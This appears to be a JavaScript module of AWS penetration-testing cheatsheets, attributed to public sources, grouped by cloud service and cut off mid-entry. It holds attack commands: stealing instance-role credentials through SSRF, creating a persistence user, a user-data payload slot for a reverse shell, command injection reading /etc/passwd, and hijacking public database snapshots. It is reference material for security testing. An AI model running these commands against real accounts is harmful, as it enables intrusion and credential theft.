// Field cheatsheets attached to TRACE service nodes.
//
// RayRT's post is CC BY 4.0, so its commands are copied here with attribution
// and a list of the changes TRACE made. The Pentest Book repository publishes no
// license, so TRACE copies only its functional commands and tool invocations,
// with attribution and TRACE's own labels. Its prose, the multi-line bucket
// enumeration script, and the services summary table are linked, not copied.
// HackTricks Cloud's AWS Pentesting page supplies the methodology, whoami
// commands, and tool catalog. TRACE's own layer (phases and links to the
// AWS-sourced counters in field-counters.js) is kept apart at the end of this file.
export const cheatsheetReviewDate='2 December 2026';

export const rayrt={
  title:'AWS Pentesting Cheatsheet',
  author:'RayRT',
  posted:'21 July 2021',
  url:'https://rayrt.gitlab.io/posts/AWS-Pentest-Cheatsheet/',
  license:'CC BY 4.0',
  licenseUrl:'https://creativecommons.org/licenses/by/4.0/',
  changes:[
    'Commands are grouped under the TRACE service they query.',
    '"aws sts get-caller identity" corrected to "aws sts get-caller-identity".',
    '"--user-name &user" corrected to "--user-name $user".',
    'The missing local destination (".") added to "aws s3 cp".',
    '"scout –help" (en dash) corrected to "scout --help".',
  ],
};

export const pentestBookCommit='fef2fe741876d7bd6552f93ca10998fbfa7070c7';
export const pentestBook={
  title:'Pentest Book: Cloud / AWS',
  author:'six2dez',
  url:'https://www.pentest-book.com/enumeration/cloud/aws',
  reviewedSource:`https://github.com/six2dez/pentest-book/blob/${pentestBookCommit}/enumeration/cloud/aws.md`,
  license:'No license published',
  notCopied:'The author\'s explanatory prose, the multi-line read-access bucket enumeration script, and the AWS services summary table.',
  changes:[
    'Commands only, grouped under the TRACE service they query; labels are TRACE\'s.',
    '"–snapshot-id" (en dash) corrected to "--snapshot-id".',
  ],
};

export const hacktricksMethodologyCommit='2191a33356076d0232462d44a0556d8ccf4f18f5';
export const hacktricksMethodology={
  title:'AWS Pentesting',
  author:'HackTricks Cloud',
  url:'https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/index.html',
  reviewedSource:`https://github.com/HackTricks-wiki/hacktricks-cloud/blob/${hacktricksMethodologyCommit}/src/pentesting-cloud/aws-security/README.md`,
  changes:['Commands are grouped under the TRACE service they query; the methodology is condensed into six steps.'],
};

const cmd=(label,code)=>({label,code});
const group=(title,commands)=>({title,commands});

// Copied from RayRT (CC BY 4.0). Labels and commands keep the author's wording,
// except for the corrections listed in rayrt.changes.
export const rayrtServiceCommands={
  iam:[
    group('Identities and policies',[
      cmd('Enumerate users','aws iam list-users'),
      cmd('Enumerate Groups','aws iam list-groups'),
      cmd('Enumerate IAM roles','aws iam list-roles'),
      cmd('Enumerate IAM policies','aws iam list-policies'),
      cmd('Check MFA devices for users','aws iam list-virtual-mfa-devices'),
    ]),
    group('One user in depth',[
      cmd('Enumerate login profile','aws iam get-login-profile --user-name $user'),
      cmd('Enumerate Groups for that user','aws iam list-groups-for-user --user-name $user'),
      cmd('Enumerate policies attached to that user','aws iam list-attached-user-policies --user-name $user'),
      cmd('Enumerate certificates for that user','aws iam list-signing-certificates --user-name $user'),
      cmd('Enumerate SSH keys for that user','aws iam list-ssh-public-keys --user-name $user'),
      cmd('Get SSH Keys details','aws iam get-ssh-public-key --user-name $user --encoding PEM --ssh-public-key-id APKAUAWOPGE5M47NZEIT'),
    ]),
    group('Group, customer-managed, and role policies',[
      cmd('Enumerate group attached Policies','aws iam list-group-policies --group-name ad-admin\naws iam list-attached-group-policies --group-name ad-admin'),
      cmd('Searching for customer managed policies','aws iam list-policies --scope Local | grep -A2 PolicyName'),
      cmd('Check for policy details of ad-customer-managed-policy','aws iam get-policy --policy-arn arn:aws:iam::276384657722:policy/ad-customer-managed-policy'),
      cmd('Get the policy version document to check permissions that the policy grants','aws iam get-policy-version --policy-arn arn:aws:iam::276384657722:policy/ad-customer-managed-policy --version-id v1'),
      cmd('Enumerate details for roles','aws iam get-role --role-name ad-loggingrole'),
      cmd('Enumerate policies attached to roles','aws iam list-attached-role-policies --role-name ad-loggingrole\naws iam list-role-policies --role-name ad-loggingrole'),
    ]),
    group('Cross-account ("unauthenticated") principal check',[
      cmd('Apply to a bucket you own. If setting the policy succeeds, the target principal exists; if it fails, it does not.',`{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Sid": "Example permissions",
            "Effect": "Deny",
            "Principal": {
                "AWS": "arn:aws:iam::TargetAccountID:role/role_name"
            },
            "Action": "s3:ListBucket",
            "Resource": "arn:aws:s3:::*bucket you own*"
        }
    ]
}`),
    ]),
    group('Persistence: new user with console password',[
      cmd('Create user','aws iam create-user --user-name eviluser'),
      cmd('Login profile (create-login-profile.json)',`{
  "UserName": "eviluser",
  "Password": "SuperSecretPassword",
  "PasswordResetRequired": false
}`),
      cmd('Attach the login profile to the new user','aws iam create-login-profile --cli-input-json file://create-login-profile.json'),
    ]),
    group('Pacu',[
      cmd('Install','mkdir pacu && cd pacu\npython3 -m venv venv && source venv/bin/activate\npip install -U pacu'),
      cmd('Import AWS keys for a specific profile','import_keys <profile name>'),
      cmd('Detect if keys are honey token keys','run iam__detect_honeytokens'),
      cmd('Enumerate account information and permissions','run iam__enum_users_roles_policies_groups\nrun iam__enum_permissions\nwhoami'),
      cmd('Check for privilege escalation','run iam__privesc_scan'),
    ]),
    group('Leaked keys (code-search dorks)',[
      cmd('Creds/Keys','filename:.bash_profile aws\nfilename:credentials aws_access_key_id\nfilename:credentials aws_secret_access_key'),
    ]),
    group('ScoutSuite findings listed for IAM',[
      cmd('Findings','Cross-Account AssumeRole Policy Lacks External ID and MFA\nLack of Key Rotation for (Active) Days\nUser without MFA'),
    ]),
  ],
  sts:[
    group('Caller identity',[
      cmd('Enumerate caller identity (whoami)','aws sts get-caller-identity'),
      cmd('You got keys? WhoAreYou?',`aws sts get-caller-identity --query "Arn" --output text | cut -d'/' -f2`),
    ]),
  ],
  s3:[
    group('Buckets and objects',[
      cmd('Enumerate all buckets','aws s3api list-buckets --query "Buckets[].Name"'),
      cmd('List S3 Buckets','aws s3api list-buckets'),
      cmd('Enumerate bucket objects','aws s3api list-objects-v2 --bucket data-extractor-repo\naws s3api list-objects --bucket file-uploader-saved-files'),
      cmd('Enumerate object versions','aws s3api list-object-versions --bucket data-extractor-repo'),
      cmd('Download objects from the S3 bucket','aws s3 cp s3://file-uploader-saved-files/flag .'),
      cmd('Create a bucket','aws s3api create-bucket --bucket my-bucket --region us-east-1'),
      cmd('Enumerate Bucket Location','aws s3api get-bucket-location --bucket data-extractor-repo'),
    ]),
    group('Public access, policies, and ACLs',[
      cmd('Check if S3 bucket is public','aws s3api get-public-access-block --bucket data-extractor-repo'),
      cmd('Enumerate bucket policy','aws s3api get-bucket-policy --bucket insecurecorp-code --output text | python -m json.tool'),
      cmd('Enumerate buckets ACLs and object ACLs','aws s3api get-bucket-acl --bucket file-uploader-saved-files\naws s3api get-object-acl --bucket file-uploader-saved-files --key flag'),
      cmd('Modify bucket policy','aws s3api put-bucket-policy --bucket $bucketName --policy file://policy.json'),
      cmd('Modify bucket ACL','aws s3api put-bucket-acl --bucket $bucketName --access-control-policy file://acl.json'),
    ]),
    group('Search-engine dorks',[
      cmd('S3','site:http://s3.amazonaws.com intitle:index.of.bucket\nsite:http://amazonaws.com inurl:".s3.amazonaws.com/"\nsite:.s3.amazonaws.com "Company"\nintitle:index.of.bucket\nsite:http://s3.amazonaws.com intitle:Bucket loading\nsite:*.amazonaws.com inurl:index.html\nsite:s3.amazonaws.com filetype:sql\nsite:s3.amazonaws.com filetype:json\nsite:s3.amazonaws.com intext:"AccessKeyId"\nsite:s3.amazonaws.com ext:log'),
    ]),
    group('ScoutSuite findings listed for S3',[
      cmd('Findings','All Actions Authorized to All Principals\nBucket Public Access Via Policy'),
    ]),
  ],
  ec2:[
    group('Instances',[
      cmd('Enumerate information about all instances','aws ec2 describe-instances'),
      cmd('Enumerate information about a specific region','aws ec2 describe-instances --region $region'),
      cmd('Enumerate information about specific instance','aws ec2 describe-instances --instance-ids $ID'),
      cmd('Decode instance user data','aws ec2 describe-instance-attribute --attribute userData --region $region --instance-id $instanceId --query UserData.Value --output text > encodeddata; base64 --decode encodeddata'),
    ]),
    group('Instance metadata',[
      cmd('Instance Metadata Service URL','curl http://169.254.169.254/latest/meta-data'),
    ]),
    group('ScoutSuite findings listed for EC2',[
      cmd('Findings','EBS Snapshot Not Encrypted\nPotential Secret in Instance User Data'),
    ]),
  ],
  vpc:[
    group('Network inventory',[
      cmd('Enumerate VPCs','aws ec2 describe-vpcs'),
      cmd('Enumerate EC2 subnets','aws ec2 describe-subnets'),
      cmd('Enumerate EC2 network interfaces','aws ec2 describe-network-interfaces'),
      cmd('List DirectConnect (VPN) connections','aws directconnect describe-connections'),
    ]),
  ],
  lambda:[
    group('Layers',[
      cmd('Enumerate lambda layers','aws lambda list-layers'),
      cmd('Enumerate lambda layers versions and compatible runtimes','aws lambda list-layer-versions --layer-name php-runtime'),
      cmd('Enumerate lambda layer version information','aws lambda get-layer-version --layer-name php-runtime --version-number 2'),
    ]),
    group('Functions and events',[
      cmd('Enumerate lambda functions','aws lambda list-functions'),
      cmd('Enumerate lambda function details','aws lambda get-function --function-name $functionName'),
      cmd('Enumerate events','aws lambda list-event-source-mappings --function-name $functionName'),
    ]),
  ],
  dynamodb:[
    group('Tables and items',[
      cmd('Enumerate tables associated with the current account','aws dynamodb list-tables'),
      cmd('Enumerate information about the table','aws dynamodb describe-table --table-name $tableName'),
      cmd('Enumerate items and attributes in a table','aws dynamodb scan --table-name $tableName'),
      cmd('Enumerate backup of a table','aws dynamodb describe-backup --backup-arn $backupArn'),
      cmd('Add new table to your account','aws dynamodb create-table --attribute-definitions --table-name --key-schema'),
      cmd('Edit an item attribute or adds new item to the table','aws dynamodb update-item --table-name --key'),
    ]),
  ],
  rds:[
    group('Instances and leaked credentials',[
      cmd('List AWS RDS (SQL)','aws rds describe-db-instances --region $regionName'),
      cmd('Creds/Keys dork','rds.amazonaws.com password'),
    ]),
  ],
  secretsmanager:[
    group('Secrets',[
      cmd('List all secrets, sorts by Name',`aws secretsmanager list-secrets --query 'sort_by(SecretList, &Name)[]'`),
      cmd('Get specific secret, as jq','aws secretsmanager get-secret-value --secret-id $SECRET_ID | jq -r ".SecretString"'),
      cmd('Python3 script, get all secrets',`#!/usr/bin/env python3

import json
import subprocess

secrets = json.loads(subprocess.getoutput("aws secretsmanager list-secrets"))
for secret in secrets.values():
    for s in secret:
        name = s.get('Name')
        data = json.loads(subprocess.getoutput("aws secretsmanager get-secret-value --secret-id {}".format(name)))
        value = data.get('SecretString')
        print("{}: {}".format(name, value))`),
    ]),
  ],
};

// RayRT commands with no direct TRACE node. They stay on the Sources page
// instead of being attached to a neighbouring service.
export const rayrtAccountWide=[
  group('Setup',[
    cmd('Set AWS programmatic keys for authentication (use --profile= for a new profile)','aws configure'),
  ]),
  group('CodeDeploy',[
    cmd('Enumerate WebApps','aws deploy list-applications'),
  ]),
  group('ScoutSuite',[
    cmd('Installation','virtualenv -p python3 venv\nsource venv/bin/activate\npip install scoutsuite\nscout --help'),
    cmd('Run','scout aws --profile myprofile'),
  ]),
];

// Copied from Pentest Book at pentestBookCommit: commands and tool invocations
// only, with TRACE's labels. See pentestBook.changes and pentestBook.notCopied.
const imdsPaths=`http://instance-data
http://169.254.169.254
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/user-data/iam/security-credentials/[ROLE NAME]
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE NAME]
http://169.254.169.254/latest/meta-data/iam/security-credentials/PhotonInstance
http://169.254.169.254/latest/meta-data/ami-id
http://169.254.169.254/latest/meta-data/reservation-id
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
http://169.254.169.254/latest/meta-data/public-keys/[ID]/openssh-key
http://169.254.169.254/latest/meta-data/iam/security-credentials/dummy
http://169.254.169.254/latest/meta-data/iam/security-credentials/s3access
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/meta-data/public-hostname
http://169.254.169.254/latest/meta-data/network/interfaces/
http://169.254.169.254/latest/meta-data/local-ipv4`;

const keyPrefixes=`ABIA - AWS STS service bearer token
ACCA - Context-specific credential
AGPA - Group
AIDA - IAM user
AIPA - Amazon EC2 instance profile
AKIA - Access key
ANPA - Managed policy
ANVA - Version in a managed policy
APKA - Public key
AROA - Role
ASCA - Certificate
ASIA - Temporary (AWS STS) access key IDs use this prefix, but are unique only in combination with the secret access key and the session token.`;

const userDataPayload=`Content-Type: multipart/mixed; boundary="//"
MIME-Version: 1.0

--//
Content-Type: text/cloud-config; charset="us-ascii"
MIME-Version: 1.0
Content-Transfer-Encoding: 7bit
Content-Disposition: attachment; filename="cloud-config.txt"

#cloud-config
cloud_final_modules:
- [scripts-user, always]

--//
Content-Type: text/x-shellscript; charset="us-ascii"
MIME-Version: 1.0
Content-Transfer-Encoding: 7bit
Content-Disposition: attachment; filename="userdata.txt"

#!/bin/bash
**commands here** (reverse shell, set ssh keys...)
--//`;

const containerCredentials=group('Container credentials endpoint',[
  cmd('ECS and Fargate task-role credentials','curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI'),
]);

export const pentestBookServiceCommands={
  ec2:[
    group('Instance metadata (IMDSv1 and IMDSv2)',[
      cmd('IMDSv1: a plain GET, often disabled on newer instances','curl http://169.254.169.254/latest/meta-data/'),
      cmd('IMDSv2: request a session token, then use it',`TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \\
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" 2>/dev/null)
curl -H "X-aws-ec2-metadata-token: $TOKEN" \\
  http://169.254.169.254/latest/meta-data/`),
      cmd('Which versions an instance accepts (HttpTokens required = IMDSv2 only, optional = both)',`aws ec2 describe-instances --query 'Reservations[].Instances[].MetadataOptions'`),
      cmd('Role name, then that role\'s credentials',`TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \\
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \\
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "Role: $ROLE"
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \\
  http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE`),
      cmd('Use the returned credentials',`export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."
aws sts get-caller-identity`),
      cmd('Same request through a reachable proxy','curl --proxy vulndomain.target.com:80 http://169.254.169.254/latest/meta-data/iam/security-credentials/ && echo'),
      cmd('Same request through an SSRF parameter','curl http://<ec2-ip-address>/\\?url\\=http://169.254.169.254/latest/meta-data/iam/security-credentials/\ncurl http://example.com/?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ISRM-WAF-Role'),
      cmd('Host header pointed at the metadata address',`curl -s http://<ec2-ip-address>/latest/meta-data/ -H 'Host:169.254.169.254'`),
      cmd('Encoded forms of the metadata address',`http://169.254.169.254/           # Standard
http://2852039166/                 # Decimal
http://0xA9FEA9FE/                 # Hex
http://[::ffff:169.254.169.254]/   # IPv6
http://[::ffff:a9fe:a9fe]/latest/meta-data/
http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/meta-data/`),
      cmd('Metadata paths worth reading',imdsPaths),
      cmd('On-host metadata helper','ec2-metadata -h'),
    ]),
    group('Instances, snapshots, and security groups',[
      cmd('Inventory','aws ec2 describe-instances\naws ssm describe-instance-information\naws ec2 describe-snapshots\naws ec2 describe-snapshots --owner-ids {user-id}'),
      cmd('Security groups for one VPC group','aws ec2 describe-security-groups --group-ids <VPC Security Group ID> --region <region>'),
      cmd('Security groups open to 0.0.0.0/0',`aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values='0.0.0.0/0' --query "SecurityGroups[*].[GroupName]" --output text`),
      cmd('SSH in and read a mounted volume','ssh -i ".ssh/key.pem" <user>@<instance-ip>\nsudo mount /dev/xvdb1 /mnt\ncat /mnt/home/ubuntu/setupNginx.sh'),
    ]),
    group('Access and execution paths',[
      cmd('Push a temporary key with EC2 Instance Connect','aws ec2 describe-instances | jq ".[][].Instances | .[] | {InstanceId, KeyName, State}"\naws ec2-instance-connect send-ssh-public-key --region us-east-1 --instance-id INSTANCE_WE_GOT_PREVIOUSLY --availability-zone zone --instance-os-user ubuntu --ssh-public-key file://shortkey.pub'),
      cmd('Image an instance and launch your own copy',`aws ec2 describe-images --region specific-region
aws ec2 create-image --instance-id ID --name "EXPLOIT" --description "Export AMI" --region specific-region
aws ec2 import-key-pair --key-name "EXPLOIT" --public-key-material fileb:///publickeyfile
aws ec2 describe-images --filters "Name=name,Values=EXPLOIT"
aws ec2 run-instances --image-id {} --security-group-ids "" --subnet-id {} --count 1 --instance-type t2.micro --key-name EXPLOIT`),
      cmd('Volume from a snapshot, attached to an instance','aws ec2 create-volume --snapshot-id snapshot_id --availability-zone zone\naws ec2 attach-volume --volume-id above-volume-id --instance-id instance-id --device /dev/sdf'),
      cmd('Replace user data (privilege escalation)','aws ec2 modify-instance-attribute --instance-id=xxx --attribute userData --value file://file.b64.txt'),
      cmd('file.txt for the user-data replacement (base64 file.txt > file.b64.txt)',userDataPayload),
      cmd('Boot script pulled from S3 (writable bucket = control of the instance)','#!/bin/bash\naws s3 cp s3://example-boot-bucket/start_script.sh /root/start_script.sh\nchmod +x /root/start_script.sh\n/root/start_script.sh'),
    ]),
    group('Public EBS snapshots',[
      cmd('Find a public snapshot by content','aws ec2 describe-snapshots --region us-east-1 --restorable-by-user-ids all | grep -C 10 "company secrets"'),
      cmd('Find your own instance and zone','aws ec2 describe-instances --filters Name=tag:Name,Values=attacker-machine'),
      cmd('Create a volume from it and attach it','aws ec2 create-volume --snapshot-id snap-03616657ede4b9862 --availability-zone <ZONE-HERE>\naws ec2 attach-volume --device /dev/sdh --instance-id <INSTANCE-ID> --volume-id <VOLUME-ID>\naws ec2 describe-volumes --filters Name=volume-id,Values=<VOLUME-ID>'),
      cmd('Mount and browse it','sudo lsblk\nsudo mount /dev/xvdh1 /mnt\ncd /mnt/home/user/companydata'),
      cmd('Secrets in public EBS (Dufflebag)','# https://github.com/bishopfox/dufflebag'),
    ]),
    group('Tools',[
      cmd('EC2 shadow-copy attack (CloudCopy)','# https://github.com/Static-Flow/CloudCopy'),
      cmd('EC2 secrets recovery (ud-peep)','# https://github.com/akhil-reni/ud-peep'),
    ]),
  ],
  ecs:[containerCredentials],
  fargate:[containerCredentials],
  eks:[
    group('Cluster access',[
      cmd('List clusters, write a kubeconfig, read secrets',`aws eks list-clusters | jq -rc '.clusters'
aws eks update-kubeconfig --name example
kubectl get secrets`),
    ]),
  ],
  s3:[
    group('Basic commands',[
      cmd('List, copy, sync, and remove',`aws s3 ls s3://
aws s3api list-buckets
aws s3 ls s3://bucket.com
aws s3 ls --recursive s3://bucket.com
aws s3 sync s3://bucketname s3-files-dir
aws s3 cp s3://bucket-name/<file> <destination>
aws s3 cp/mv test-file.txt s3://bucket-name
aws s3 rm s3://bucket-name/test-file.txt`),
      cmd('Owner and object metadata','aws s3api get-bucket-acl --bucket bucket-name # Check owner\naws s3api head-object --bucket bucket-name --key file.txt # Check file metadata'),
      cmd('With a region or profile','aws s3 ls s3://bucket-name-here --region \naws s3api get-bucket-acl --bucket bucket-name-here\naws s3 cp readme.txt  s3://bucket-name-here --profile newuserprofile'),
    ]),
    group('Find buckets',[
      cmd('From a keyword or company name',`# https://github.com/nahamsec/lazys3
ruby lazys3.rb companyname

# https://github.com/initstring/cloud_enum
python3 cloud_enum.py -k companynameorkeyword

# https://github.com/gwen001/s3-buckets-finder
php s3-buckets-bruteforcer.php --bucket gwen001-test002

# https://github.com/cr0hn/festin
festin mydomain.com
festin -f domains.txt`),
      cmd('Public bucket indexes','https://buckets.grayhatwarfare.com\nhttps://github.com/eth0izzle/bucket-stream'),
      cmd('Search-engine dork','site:.s3.amazonaws.com "Company"'),
    ]),
    group('Check bucket permissions and files',[
      cmd('flumberbuckets',`# https://github.com/fellchase/flumberboozle/tree/master/flumberbuckets
alias flumberbuckets='sudo python3 PATH/flumberboozle/flumberbuckets/flumberbuckets.py -p'
echo "bucket" | flumberbuckets -si -
cat hosts.txt | flumberbuckets -si -`),
      cmd('S3Scanner',`# https://github.com/sa7mon/S3Scanner
sudo python3 s3scanner.py sites.txt
sudo python ./s3scanner.py --include-closed --out-file found.txt --dump names.txt`),
      cmd('s3-inspector','# https://github.com/clario-tech/s3-inspector\npython s3inspector.py'),
      cmd('AWSBucketDump',`# https://github.com/jordanpotti/AWSBucketDump
source /home/cloudhacker/tools/AWSBucketDump/bin/activate
touch s.txt
sed -i "s,$,-$bapname-awscloudsec,g" /home/cloudhacker/tools/AWSBucketDump/BucketNames.txt
python AWSBucketDump.py -D -l BucketNames.txt -g s.txt`),
      cmd('aws-s3-data-finder','# https://github.com/Ucnt/aws-s3-data-finder/\npython3 find_data.py -n bucketname -u'),
      cmd('aws-extender-cli','# https://github.com/VirtueSecurity/aws-extender-cli\npython3 aws_extender_cli.py -s S3 -b flaws.cloud'),
    ]),
    group('Bucket pillaging with Pacu',[
      cmd('Install and run',`sudo apt-get install python3-pip
git clone https://github.com/RhinoSecurityLabs/pacu
cd pacu
sudo bash install.sh
sudo aws configure
sudo python3 pacu.py`),
      cmd('Find, list, and download',`Pacu > import_keys --all
Pacu > run s3__bucket_finder -d glitchcloud
Pacu > aws s3 ls s3://glitchcloud
Pacu > aws s3 sync s3://glitchcloud s3-files-dir`),
    ]),
  ],
  iam:[
    group('Credentials and profiles',[
      cmd('Credentials file','# ~/.aws/credentials\n[default]\naws_access_key_id = XXX\naws_secret_access_key = XXXX'),
      cmd('Environment variables','export AWS_ACCESS_KEY_ID=\nexport AWS_SECRET_ACCESS_KEY=\nexport AWS_DEFAULT_REGION='),
      cmd('Check that keys are valid','aws sts get-caller-identity\naws sdb list-domains --region us-east-1'),
      cmd('Add stolen credentials as a profile (add aws_session_token under [stolen] in ~/.aws/credentials)','aws configure --profile stolen\naws sts get-caller-identity --profile stolen'),
      cmd('Account ID from an access key','aws sts get-access-key-info --access-key-id=ASIA1234567890123456'),
    ]),
    group('Users, keys, and policies',[
      cmd('Basic enumeration',`aws iam get-account-password-policy
aws sts get-session-token
aws iam list-users
aws iam list-roles
aws iam list-access-keys --user-name <username>
aws iam create-access-key --user-name <username>
aws iam list-attached-user-policies --user-name XXXX
aws iam get-policy
aws iam get-policy-version`),
      cmd('Policies available, and one policy\'s default version',`aws --profile "$profile" iam list-policies | jq -r ".Policies[].Arn"
aws --profile "$profile" iam get-policy --policy-arn "$i" --query "Policy.DefaultVersionId" --output text`),
      cmd('Every policy document in one pass (search for Action/Resource */*)',`profile="test"; for i in $(aws --profile "$profile" iam list-policies | jq -r '.Policies[].Arn'); do echo "Describing policy $i" && aws --profile "$profile" iam get-policy-version --policy-arn "$i" --version-id $(aws --profile "$profile" iam get-policy --policy-arn "$i" --query 'Policy.DefaultVersionId' --output text); done | tee /tmp/policies.log`),
      cmd('Managed policies for a user, group, and role',`aws --profile "test" iam list-attached-user-policies --user-name "test-user"
aws --profile "test" iam list-attached-group-policies --group-name "test-group"
aws --profile "test" iam list-attached-role-policies --role-name "test-role"`),
      cmd('Inline policies for a user, group, and role',`aws --profile "test" iam list-user-policies --user-name "test-user"
aws --profile "test" iam list-group-policies --group-name "test-group"
aws --profile "test" iam list-role-policies --role-name "test-role"`),
      cmd('Read inline policy documents',`aws --profile "test" iam get-user-policy --user-name "test-user" --policy-name "test-policy"
aws --profile "test" iam get-group-policy --group-name "test-group" --policy-name "test-policy"
aws --profile "test" iam get-role-policy --role-name "test-role" --policy-name "test-policy"`),
      cmd('Role details','aws --profile "test" iam get-role --role-name "test-role"'),
    ]),
    group('Escalation paths',[
      cmd('Attach a role to an instance you control',`aws iam create-instance-profile --instance-profile-name YourNewRole-Instance-Profile
aws iam add-role-to-instance-profile --role-name YourNewRole --instance-profile-name YourNewRole-Instance-Profile
aws ec2 associate-iam-instance-profile --instance-id YourInstanceId --iam-instance-profile Name=YourNewRole-Instance-Profile
aws --profile test sts get-caller-identity`),
      cmd('Shadow-admin review',`aws iam list-attached-user-policies --user-name {}
aws iam get-policy-version --policy-arn provide_policy_arn --version-id $(aws iam get-policy --policy-arn provide_policy_arn --query 'Policy.DefaultVersionId' --output text)
aws iam list-user-policies --user-name {}
aws iam get-user-policy --policy-name policy_name_from_above_command --user-name {} | python -m json.tool`),
      cmd('Permissions to look for','iam:CreatUser\niam:CreateLoginProfile\niam:UpdateProfile\niam:AddUserToGroup'),
    ]),
    group('Key-ID prefixes',[cmd('Prefix meaning',keyPrefixes)]),
    group('Tools',[
      cmd('enumerate-iam',`# https://github.com/andresriancho/enumerate-iam
python enumerate-iam.py --access-key XXXXXXXXXXXXX --secret-key XXXXXXXXXXX
python enumerate-iam.py --access-key "ACCESSKEY" --secret-key "SECRETKEY" (--session-token "$AWS_SESSION_TOKEN")`),
      cmd('aws_escalate','# https://github.com/RhinoSecurityLabs/Security-Research/blob/master/tools/aws-pentest-tools/aws_escalate.py\npython aws_escalate.py'),
      cmd('nimbostratus','# https://github.com/andresriancho/nimbostratus\npython2 nimbostratus dump-permissions'),
      cmd('ScoutSuite','# https://github.com/nccgroup/ScoutSuite\npython3 scout.py aws'),
      cmd('Cloudsplaining','# https://github.com/salesforce/cloudsplaining\ncloudsplaining download\ncloudsplaining scan'),
      cmd('Permission enumeration without logging','# https://github.com/Frichetten/aws_stealth_perm_enum'),
      cmd('Users and roles from only an account ID','# https://github.com/Frichetten/enumate_iam_using_bucket_policy'),
      cmd('Console link from credentials (aws_consoler)','# https://github.com/NetSPI/aws_consoler\naws_consoler -a ASIAXXXX -s SECRETXXXX -t TOKENXXXX'),
      cmd('Chained role assumption (AWSRoleJuggler)',`# https://github.com/hotnops/AWSRoleJuggler/
./find_circular_trust.py
python aws_role_juggler.py -r arn:aws:iam::123456789:role/BuildRole arn:aws:iam::123456789:role/GitRole arn:aws:iam::123456789:role/ArtiRole`),
      cmd('IAMFinder','# https://github.com/prisma-cloud/IAMFinder\npython3 iamfinder.py init\npython3 iamfinder.py enum_user --aws_id 123456789012'),
      cmd('PMapper','# https://github.com/nccgroup/PMapper'),
      cmd('Prowler',`# https://github.com/prowler-cloud/prowler
prowler aws --categories internet-exposed
prowler aws --categories secrets
prowler -c ec2_elastic_ip_shodan --shodan $SHODAN_API_KEY --verbose
prowler aws --severity critical high`),
    ]),
  ],
  sts:[
    group('Identity and session calls',[
      cmd('Who the credentials belong to','aws sts get-caller-identity'),
      cmd('Account ID from an access key','aws sts get-access-key-info --access-key-id=ASIA1234567890123456'),
      cmd('Session token','aws sts get-session-token'),
    ]),
    group('Key-ID prefixes',[cmd('Prefix meaning',keyPrefixes)]),
  ],
  lambda:[
    group('Functions',[
      cmd('List and inspect','aws lambda list-functions\naws lambda get-function --function-name <FUNCTION-NAME>\naws lambda get-policy'),
      cmd('Download function code',`aws lambda list-functions
aws lambda get-function --function-name name_we_retrieved_from_above --query 'Code.Location'
wget -O myfunction.zip URL_from_above_step`),
    ]),
    group('Attacks',[
      cmd('OS command injection through an API endpoint','curl "https://API-endpoint/api/stringhere"\nhttps://API-endpoint/api/hello;id;w;cat%20%2fetc%2fpasswd'),
      cmd('Credential files to read via XXE or SSRF','/proc/self/environ\n/proc/[1..20]/environ'),
      cmd('SQLMap through Lambda (lambda-proxy)','# https://github.com/puresec/lambda-proxy\npython3 main.py\nsqlmap -r request.txt'),
      cmd('Pseudo Lambda shell (splash)','# https://github.com/twistlock/splash'),
    ]),
  ],
  apigateway:[
    group('Stages',[cmd('List API stages','aws apigateway get-stages')]),
  ],
  rds:[
    group('Instances',[cmd('List database instances','aws rds describe-db-instances')]),
    group('Restore a public snapshot',[
      cmd('Find a public snapshot','aws rds describe-db-snapshots --include-public --snapshot-type public --db-snapshot-identifier arn:aws:rds:us-east-1:159236164734:snapshot:globalbutterdbbackup'),
      cmd('Restore it into an instance','aws rds restore-db-instance-from-db-snapshot --db-instance-identifier recoverdb --publicly-accessible --db-snapshot-identifier arn:aws:rds:us-east-1:159236164734:snapshot:globalbutterdbbackup --availability-zone us-east-1b'),
      cmd('Check the restored instance','aws rds describe-db-instances --db-instance-identifier recoverdb'),
      cmd('Reset the master password','aws rds modify-db-instance --db-instance-identifier recoverdb --master-user-password NewPassword1 --apply-immediately\naws rds describe-db-instances'),
      cmd('Connect (open 3306 in the security group if needed)','nc rds-endpoint 3306 -zvv\nmysql -u <username> -p -h <rds-instance-endpoint>'),
    ]),
  ],
  ecr:[
    group('Images and layers',[
      cmd('Log in, pull, and inspect',`aws ecr get-login
aws ecr get-login-password | docker login --username AWS --password-stdin XXXXXXXXX.dkr.ecr.eu-west-1.amazonaws.com/some-registry && docker pull XXXXXXXX.dkr.ecr.eu-west-1.amazonaws.com/docker-test:latest && docker inspect docker-test`),
      cmd('List images, read a manifest, download a layer',`aws ecr list-images --repository-name REPO_NAME --registry-id ACCOUNT_ID
aws ecr batch-get-image --repository-name XXXX --registry-id XXXX --image-ids imageTag=latest
aws ecr get-download-url-for-layer --repository-name XXXX --registry-id XXXX --layer-digest "sha256:XXXXX"`),
      cmd('Container attack toolkit (ccat)','# https://github.com/RhinoSecurityLabs/ccat\ndocker run -it -v ~/.aws:/root/.aws/ -v /var/run/docker.sock:/var/run/docker.sock -v ${PWD}:/app/ rhinosecuritylabs/ccat:latest'),
    ]),
  ],
  cloudfront:[
    group('Alternate-domain hijack check',[
